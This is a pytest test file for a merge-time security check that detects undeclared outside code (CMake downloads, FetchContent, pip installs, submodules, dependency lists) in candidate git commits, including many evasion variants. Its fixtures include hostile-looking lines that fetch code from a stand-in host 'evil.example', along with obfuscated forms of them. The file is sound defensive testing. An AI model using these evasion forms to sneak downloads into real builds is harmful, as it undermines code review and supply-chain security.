"""Review 4, finding D-8 (FR-RL-01): the forms of outside code that are no manifest the merge check knew, over real git commits.

What the check trusts: the control plane's repository for "which bytes has this commit", nothing else. Everything in the two trees is
written by the candidate (or was accepted before it), so a form the reader cannot take apart is refused. FV3 of the check of the fixes added
the lists a manifest reads, and CMake commands behind brackets, variables, functions, installed code and written files."""
from __future__ import annotations

import subprocess
import time
from types import SimpleNamespace

import pytest

from asmh.core.api import ValidationError
from asmh.sched.integration import worker as W
from asmh.sched.integration.githost import GitHost
from asmh.security import outside_code as OC
from asmh.security.api import candidate_outside_code
from asmh.security.outside_code import Entry, new_outside_code

SHA = "1" * 40
IMPORT = """set(dep_root "${top_SOURCE_DIR}/.cache")
function(import_dependency NAME REPO COMMIT)
  set(zip_url "https://github.com/${REPO}/archive/${COMMIT}.zip")
  file(DOWNLOAD "${zip_url}" "${dep_root}/archive.zip")
endfunction()
"""
# a repository that already downloads: directly, through a function of its own, and with FetchContent
OLD = {
    "CMakeLists.txt": """cmake_minimum_required(VERSION 3.14) # comment ( with a bracket
project(top VERSION 1.0.0)
#[[ a block ( comment ]]
option(ALLOW_DOWNLOADS "x" OFF)
set(SOURCES a.cpp b.cpp)
add_library(top ${SOURCES})
include(cmake/import.cmake)
include(FetchContent)
set(FMT_TAG 10.0.0)
FetchContent_Declare(fmt GIT_REPOSITORY https://github.com/fmtlib/fmt GIT_TAG ${FMT_TAG})
if(ALLOW_DOWNLOADS)
  import_dependency(data acme/data abc123)
endif()
""",
    "cmake/import.cmake": IMPORT, "a.cpp": "int a;", "package.json": "{}", "docs/readme.md": "x"}


@pytest.fixture
def repo(tmp_path):
    d = tmp_path / "r"

    def git(*a):
        return subprocess.run(["git", "-C", str(d), "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a], check=True,
                              capture_output=True, text=True).stdout.strip()

    def commit(files, links=(), modules=()):
        for name, text in files.items():
            p = d / name
            if text is None:
                p.unlink()
                continue
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        for name, to in dict(links).items():
            (d / name).unlink(missing_ok=True)
            (d / name).symlink_to(to)
        git("add", "-A")
        for name, sha in dict(modules).items():
            (d / name).mkdir(parents=True, exist_ok=True)
            git("update-index", "--add", "--cacheinfo", f"160000,{sha},{name}")
        git("commit", "-qm", "c", "--allow-empty")
        return git("rev-parse", "HEAD")
    d.mkdir()
    git("init", "-q", "-b", "main")
    return SimpleNamespace(commit=commit, git=git, host=GitHost(d))


def found(repo, old, new, **kw):
    base = repo.commit(old, **{k[4:]: v for k, v in kw.items() if k.startswith("old_")})
    return candidate_outside_code(repo.host, base, repo.commit(new, **{k: v for k, v in kw.items() if not k.startswith("old_")}))


def edit(name, old, new):
    assert OLD[name].count(old) == 1
    return {name: OLD[name].replace(old, new)}


@pytest.mark.parametrize("change", [
    {}, {"a.cpp": "int a, b;"}, {"package.json": '{"x": 1}'},                       # package.json: the older check's, not named twice
    edit("CMakeLists.txt", "a.cpp b.cpp", "a.cpp b.cpp c.cpp"),
    edit("CMakeLists.txt", "1.0.0)\n#", "1.1.0)\n#"),
    edit("CMakeLists.txt", "add_library(top", "add_executable(t t.cpp)\nadd_test(NAME t COMMAND t --go install)\nset(REPO x)\nadd_library(top"),
    {"tests/CMakeLists.txt": "add_custom_command(OUTPUT x COMMAND python gen.py)\n", "cmake/more.cmake": "function(f A)\n  message(${A})\nendfunction()\n"},
    edit("CMakeLists.txt", "FetchContent_Declare(fmt GIT_REPOSITORY https://github.com/fmtlib/fmt GIT_TAG ${FMT_TAG})\n", ""),
    {"cmake/import.cmake": None, **edit("CMakeLists.txt", "  import_dependency(data acme/data abc123)\n", "")},
    {"CMakeLists.txt": None, "cmake/import.cmake": None}], ids=range(10))
def test_a_repository_that_already_downloads_keeps_changing_everything_else(repo, change):
    assert found(repo, OLD, change) == []


@pytest.mark.parametrize("change, said", [
    (edit("CMakeLists.txt", "include(FetchContent)", "include(FetchContent)\nfetchcontent_declare(evil URL https://evil.example/e.tgz)"), "evil.example"),
    (edit("CMakeLists.txt", "FMT_TAG 10.0.0", "FMT_TAG main"), "FMT_TAG main"),                       # what an old download reads
    (edit("CMakeLists.txt", "set(FMT_TAG 10.0.0)", "set(T main)\nset(FMT_TAG ${T})"), "set(T main)"),
    (edit("CMakeLists.txt", "set(FMT_TAG 10.0.0)\n", ""), "FMT_TAG 10.0.0"),                           # left out: set from outside
    (edit("CMakeLists.txt", "abc123", "def456"), "def456"),                                            # a call of the tree's own function
    ({"tests/CMakeLists.txt": "IMPORT_DEPENDENCY(more evil/more 1)\n"}, "evil/more"),
    (edit("cmake/import.cmake", "https://github.com", "https://evil.example"), "evil.example"),         # the body of that function
    (edit("cmake/import.cmake", "${top_SOURCE_DIR}/.cache", "/elsewhere"), "elsewhere"),
    ({"tests/CMakeLists.txt": "function(a)\n import_dependency(${ARGN})\nendfunction()\nfunction(b)\n a(${ARGN})\nendfunction()\nb(x evil/x 1)\n"}, "b(x evil/x 1)"),
    ({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": "set(M DOWNLOAD)\nfile(${M} https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": "ExternalProject_Add(evil URL https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake": 'CPMAddPackage("gh:evil/x@1")'}, "gh:evil/x@1"),
    ({"cmake/x.cmake": 'cmake_language(EVAL CODE "file(DOWN" "LOAD x y)")'}, "cmake_language"),
    ({"cmake/x.cmake": "execute_process(COMMAND ${GIT_EXECUTABLE} clone https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake": "execute_process(COMMAND python -m pip install evil)"}, "pip install evil"),
    ({"cmake/x.cmake": "add_custom_target(x COMMAND loader https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake.in": "FetchContent_Declare(evil URL https://evil.example/x)"}, "evil.example"),
    ({"CMakelists.TXT": "FetchContent_Declare(evil URL https://evil.example/x)"}, "evil.example"),
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "tests/CMakeLists.txt": "include(${X}/tools/more.txt)"}, "evil.example"),
    ({"CMakePresets.json": '{"configurePresets": [{"cacheVariables": {\n"FMT_TAG": "main"\n}}]}'}, "FMT_TAG"),
    # review 4, FV3: the same commands in other clothes
    ({"cmake/x.cmake": "file([[DOWNLOAD]] https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": "file([==[\nDOWNLOAD]==] https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": 'file("DOWN\\\nLOAD" https://evil.example/x x)'}, "evil.example"),
    ({"cmake/x.cmake": "function([[f]] U)\n  file(DOWNLOAD ${U} x)\nendfunction()\nf(https://evil.example/x)"}, "f(https://evil.example/x)"),
    ({"cmake/x.cmake": 'install(CODE "file(DOWNLOAD \\"https://evil.example/x\\" x)")'}, "evil.example"),
    ({"cmake/x.cmake": "install(CODE [=[execute_process(COMMAND curl evil.example/x)]=] COMPONENT c)"}, "evil.example"),
    ({"cmake/x.cmake": "install(CODE [[import_dependency(evil evil/x 1)]])"}, "evil/x"),                 # it calls a function of the tree
    ({"cmake/x.cmake": 'install(CODE "file(DOWN")'}, "file(DOWN"),                                       # cannot be taken apart
    ({"cmake/x.cmake": 'file(WRITE ${B}/y.cmake "file(DOWNLOAD https://evil.example/x x)")\ninclude(${B}/y.cmake)'}, "evil.example"),
    ({"cmake/x.cmake": 'file(WRITE y.cmake "file(DOWN")\nfile(APPEND y.cmake "LOAD https://evil.example/x x)")\ninclude(y.cmake)'}, "evil.example"),
    ({"cmake/x.cmake": 'file(WRITE y.txt "fetchcontent_populate(evil)")\nset(I y.txt)\ninclude(${B}/${I})'}, "populate(evil)"),
    ({"cmake/x.cmake": 'set(M "DOWNLOAD")\nset(C "file(${M} https://evil.example/x x)")\nfile(GENERATE OUTPUT y.cmake CONTENT "${C}")'}, "file(GENERATE"),
    ({"cmake/x.cmake": 'string(APPEND C "file(DOWN")\nstring(APPEND C "LOAD evil x)")\nfile(CONFIGURE OUTPUT y.cmake CONTENT "${C}" @ONLY)'}, "file(CONFIGURE"),
    ({"cmake/x.cmake": "file(WRITE y.cmake [[file(WRITE z.cmake [=[file(DOWNLOAD evil x)]=])]])"}, "DOWNLOAD evil"),
    ({"cmake/x.cmake": 'file(WRITE y.cmake "set(FMT_TAG main)")\ninclude(y.cmake)'}, "FMT_TAG main"),
    ({"cmake/x.cmake": 'execute_process(COMMAND ${CMAKE_COMMAND} -E echo "file(DOWNLOAD evil x)" OUTPUT_FILE y.cmake)'}, "DOWNLOAD evil"),
    ({"cmake/x.cmake": "set(T curl)\nexecute_process(COMMAND ${T} -O evil.example/x)"}, "COMMAND ${T}"),
    ({"cmake/x.cmake": "set(A cu)\nset(B rl)\nset(T ${A}${B})\nadd_custom_target(x COMMAND ${T} evil.example/x)"}, "COMMAND ${T}"),
    ({"cmake/x.cmake": "find_program(T NAMES curl)\nadd_custom_command(OUTPUT x COMMAND ${T} evil.example/x)"}, "COMMAND ${T}"),
    ({"cmake/x.cmake": "foreach(T IN ITEMS wget x)\n  execute_process(COMMAND ${T} evil.example/x)\nendforeach()"}, "COMMAND ${T}"),
    ({"cmake/x.cmake": "function(run)\n  execute_process(COMMAND ${ARGN})\nendfunction()\nrun(curl evil.example/x)"}, "run(curl"),
    ({"cmake/x.cmake": "set(A x${A}${A})\n" + "".join(f"set(A{i + 1} ${{A{i}}}${{A{i}}}${{A{i}}}${{A{i}}})\n" for i in range(40))
      + "set(A0 xxxxxxxx)\nexecute_process(COMMAND ${A40})"}, "COMMAND ${A40}"),                         # a text without end is no text without a download
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "cmake/x.cmake": "execute_process(COMMAND ${CMAKE_COMMAND} -P tools/more.txt)"}, "evil.example"),
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "cmake/x.cmake": "set(CMAKE_PROJECT_INCLUDE ${D}/more.txt)"}, "evil.example"),
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "cmake/x.cmake": "configure_file(tools/more.txt y.cmake)"}, "evil.example"),
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "CMakePresets.json": '{"toolchainFile": "${sourceDir}/tools/more.txt"}'}, "evil.example"),
    ({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x"}, "cannot be read"),
    ({"cmake/x.cmake": 'set(A "never closed)'}, "cannot be read"),
    ({"cmake/x.cmake": "set(A [==[ never closed ]=])"}, "'[==[' is never closed"), ({"cmake/x.cmake": "#[[ never closed\nset(A b)"}, "never closed"),
    ({"cmake/x.cmake": "list(APPEND " + "a " * 20 + "T curl)\nexecute_process(COMMAND ${T} evil.example/x)"}, "COMMAND ${T}"),
    ({"cmake/x.cmake": "# x\n" * 300_000}, "cannot be read"),
])
def test_a_new_or_changed_download_of_a_cmake_build_is_named(repo, change, said):
    assert said in " | ".join(found(repo, OLD, change))


@pytest.mark.parametrize("text", [
    'install(CODE "message(STATUS done)")', 'file(WRITE ${B}/y.cmake "set(A ${B})\\n")\ninclude(${B}/y.cmake)',
    'message(STATUS "use file(DOWNLOAD x) by hand")', 'file(WRITE notes.txt "see (this")', "configure_file(version.h.in version.h)",
    "set(T python3)\nadd_custom_command(OUTPUT x COMMAND ${T} gen.py)", "find_package(Git)\nexecute_process(COMMAND ${GIT_EXECUTABLE} describe)",
    "function(add_my_test N)\n  add_executable(${N} ${N}.cpp)\n  add_test(NAME ${N} COMMAND ${N} ${ARGN})\nendfunction()\nadd_my_test(t https://ok.example)",
    'set(HOMEPAGE "https://ok.example")\nset_target_properties(a PROPERTIES X ${HOMEPAGE})'])
def test_ordinary_cmake_code_that_looks_alike_is_not_named(repo, text):
    assert found(repo, OLD, {"cmake/x.cmake": text + "\n"}) == []


DYNAMIC = '[project]\nname="x"\ndynamic=["dependencies"]\nreadme="docs/readme.md"\n[tool.setuptools.dynamic]\ndependencies={file=["deps.txt"]}\n'
HATCH = '[tool.hatch.metadata.hooks.requirements_txt]\nfiles=["deps.txt"]\n'


@pytest.mark.parametrize("old, changed", [
    ({"pyproject.toml": DYNAMIC}, "deps.txt"),
    ({"pyproject.toml": DYNAMIC.replace('["deps.txt"]', '"other.txt, deps.txt"')}, "deps.txt"),
    ({"pyproject.toml": DYNAMIC.replace("dependencies={", "optional-dependencies.dev={")}, "deps.txt"),
    ({"pyproject.toml": HATCH}, "deps.txt"), ({"py/pyproject.toml": HATCH}, "py/deps.txt"),
    ({"pyproject.toml": DYNAMIC, "deps.txt": "-r more/base.lst\n"}, "more/base.lst"),                    # over two steps
    ({"requirements.txt": "-rmore/base.lst\n"}, "more/base.lst"), ({"requirements.txt": "a==1\n--constraint=pins\n"}, "pins"),
    ({"setup.cfg": "[options]\ninstall_requires = file: deps.txt\n"}, "deps.txt"),
    ({"setup.cfg": "[options.extras_require]\ndev = file: a.txt, deps.txt\n"}, "deps.txt"),
    ({"setup.py": "setup(install_requires=open('deps.txt').read().split())"}, "deps.txt"),
    ({"tox.ini": "[testenv]\ndeps =\n  -r deps.txt\n"}, "deps.txt"), ({"environment.yml": "- pip:\n  - -r deps.txt\n"}, "deps.txt"),
    ({"Dockerfile": "RUN pip install --no-cache -r deps.txt\n"}, "deps.txt"), ({"Makefile": "x:\n\tpip3 install -r deps.txt\n"}, "deps.txt")])
def test_a_file_that_a_manifest_reads_dependencies_from_is_named_when_it_changes(repo, old, changed):
    """The manifest is unchanged: it was accepted with the repository. What it reads is as much a declaration as the manifest."""
    whole = {**OLD, changed: "a==1\n", **old}
    assert f"{changed}: " in str(found(repo, whole, {changed: "evil==1\n"}))
    base = repo.git("rev-parse", "HEAD")
    assert candidate_outside_code(repo.host, base, repo.commit({"docs/readme.md": "y", "docs/notes.txt": "z", "a.cpp": "int q;"})) == []


def test_a_list_behind_a_link_is_named_when_it_changes(repo):
    base = repo.commit({**OLD, "lists/all": "a==1\n"}, links={"requirements.txt": "lists/all"})
    assert "lists/all: " in str(candidate_outside_code(repo.host, base, repo.commit({"lists/all": "evil==1\n"})))


def test_a_cmake_file_that_became_a_link_is_named(repo):
    assert "it is a link" in str(found(repo, OLD, {}, links={"cmake/import.cmake": "../docs/readme.md"}))


@pytest.mark.parametrize("name", ["Package.json", "Requirements.txt", "requirements.TXT", "PYPROJECT.toml", "Asmh.Deps.json", "sub/cargo.toml", "gemfile",
                                  "X.CsProj", "package.swift", "MODULE.bazel", "subprojects/zlib.wrap", ".cargo/config.toml", "gradle/libs.versions.toml",
                                  "Directory.Packages.props", "bun.lock", ".npmrc", "pip.conf", "flake.lock",
                                  "requirements/dev.txt", "py/requirements/ci/base.in", "dev-requirements.txt", "test.constraints.txt", "package.yaml",
                                  "gradle/deps.gradle", "tools/deps.bzl"])
def test_a_manifest_under_another_name_is_named_when_it_is_new_or_changed_only(repo, name):
    assert found(repo, OLD, {name: "evil"}) and candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD"), repo.commit({"a.cpp": "int z;"})) == []
    assert name in str(candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD"), repo.commit({name: "evil 2"})))


def test_a_submodule_is_named_when_it_is_new_or_moves_to_another_commit_only(repo):
    base = repo.commit(OLD)
    gm = '[submodule "e"]\n\tpath = e\n\turl = https://evil.example/e\n'
    added = repo.commit({".gitmodules": gm}, modules={"e": SHA})
    assert [x.split(":")[0] for x in candidate_outside_code(repo.host, base, added)] == [".gitmodules", "e"]
    assert candidate_outside_code(repo.host, base, repo.commit({}, modules={"e": SHA}))
    same = repo.commit({"a.cpp": "int q;"}, modules={"e": SHA})
    assert candidate_outside_code(repo.host, added, same) == []
    assert "e: a submodule" in str(candidate_outside_code(repo.host, same, repo.commit({}, modules={"e": "2" * 40})))
    url = repo.commit({".gitmodules": gm.replace("evil.example", "other.example")}, modules={"e": "2" * 40})
    assert ".gitmodules" in str(candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD~1"), url))
    assert candidate_outside_code(repo.host, url, repo.commit({".gitmodules": None})) == []          # taken away


def test_only_what_the_candidate_changed_counts_when_the_target_moved_on(repo):
    base = repo.commit(OLD)
    repo.git("checkout", "-qb", "cand")
    cand = repo.commit({"a.cpp": "int c;"})
    repo.git("checkout", "-q", "main")
    target = repo.commit({"cmake/x.cmake": "file(DOWNLOAD https://ok.example/x x)"})
    assert base != target and candidate_outside_code(repo.host, target, cand) == []


def test_the_merge_check_refuses_what_is_found_and_what_cannot_be_read(repo, monkeypatch):
    base = repo.commit(OLD)
    cand = repo.commit({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x x)"})
    monkeypatch.setattr(W, "_task", lambda engine, tid: SimpleNamespace(
        state="VERIFIED", data={"project_id": "prj_1", "verification_job": {"by": "asmh-verification-controller", "candidate": cand}}))

    def undeclared(host, port=candidate_outside_code):
        return W.merge_checks(None, evidence_store_of=lambda p: None, evidence_status=lambda *a, **k: "CURRENT", current_versions_of=lambda p, d: None,
                              policy_allows=lambda a, b: True, policy_version=lambda: "1", host_of=lambda pid: host,
                              outside_code_of=port).undeclared_dependencies("tsk_1")
    repo.git("branch", "-f", "side", base)
    host = SimpleNamespace(**{n: getattr(repo.host, n) for n in ("changed_paths", "merge_base", "entries", "blobs", "file_reader")}, head=lambda b: base)
    assert "evil.example" in str(undeclared(host)) and undeclared(host, None) == []

    def unreadable(oids):
        raise ValidationError("object is not a readable blob")
    host.blobs = unreadable
    assert undeclared(host)[0].code == W.CHECK_ERROR if hasattr(undeclared(host)[0], "code") else "fail closed" in str(undeclared(host))


# ------------------------------------------------------------------------------------------------ FR-11-3: time
MB = 1_000_000
_LONG = {   # a file that is all one word (or one statement) of what a search looks for, at the size the check still reads
    "git": ("CMakeLists.txt", 'add_custom_target(x COMMAND "%s")', "git "), "pip": ("CMakeLists.txt", 'add_custom_target(x COMMAND "%s")', "pip "),
    "verb": ("CMakeLists.txt", 'add_custom_target(x COMMAND "%s")', "clone install "), "bracket": ("CMakeLists.txt", "set(X %s)", "[[ "),
    "bracket=": ("CMakeLists.txt", "set(X %s)", "[=[ ]] "), "comment": ("CMakeLists.txt", "%s", "#[[ \n"), "list": ("CMakeLists.txt", "list(APPEND X %s)", "a.c "),
    "loads": ("CMakeLists.txt", "set_property(CMAKE_%s- x)", "INCLUDE"), "loads2": ("CMakeLists.txt", "list(APPEND X %s)", "CMAKE_INCLUDE_X "),
    "make": ("Makefile", "%s", "pip "), "make -r": ("Makefile", "pip%s", " -r"), "setup.py": ("setup.py", "%s", "pip '"), "lines": ("requirements.txt", "%s", "\n"),
    "preset": ("CMakePresets.json", "%s}", '"toolchainFile":{'), "preset2": ("CMakePresets.json", '"CMAKE_%s', "INCLUDE")}


@pytest.mark.parametrize("what", [*_LONG, "functions", "variables"])
def test_no_file_of_a_candidate_holds_the_plane(what):
    """Each took minutes to hours (the time grew with the square of the size), and nothing else of the plane runs meanwhile."""
    if what in _LONG:
        path, form, word = _LONG[what]
        text = form % (word * (MB // len(word)))[:MB]
    else:
        path, n = "CMakeLists.txt", 15_000
        text = "".join(f"function(f{i} x)\nf{i + 1}(${{x}})\nendfunction()\n" for i in range(n)) + f"function(f{n} x)\nexecute_process(COMMAND ${{x}})\nendfunction()\nf0(curl x)\n" \
            if what == "functions" else "cpmaddpackage(${V0})\n" + "".join(f"set(V{i} ${{V{i + 1}}})\n" for i in reversed(range(2 * n)))
    files = {path: text.encode(), "CMakeLists.txt": text.encode() if path == "CMakeLists.txt" else b""}
    start = time.process_time()
    got = new_outside_code({}, {p: Entry("100644", p) for p in files}, lambda oids: {o: files[o] for o in oids})
    assert time.process_time() - start < 20
    assert bool(got) == (what in ("bracket", "bracket=", "comment", "lines", "functions", "variables")), got[:2]


@pytest.mark.parametrize("text, names", [
    ("RUN pip install -r a.txt -c 'b.txt' && x", ["a.txt", "b.txt"]), ("x -r a.txt\npip install y\n -r b.txt", []), ("python3 -m pip3 install\n-r a.txt -r b.txt", ["a.txt"]),
    ("pip install --requirement=a.txt; pip install -r\nb.txt -r c.txt", ["a.txt", "b.txt"])])
def test_the_lists_a_line_gives_to_pip(text, names):
    assert list(OC._pip_lists(text)) == names
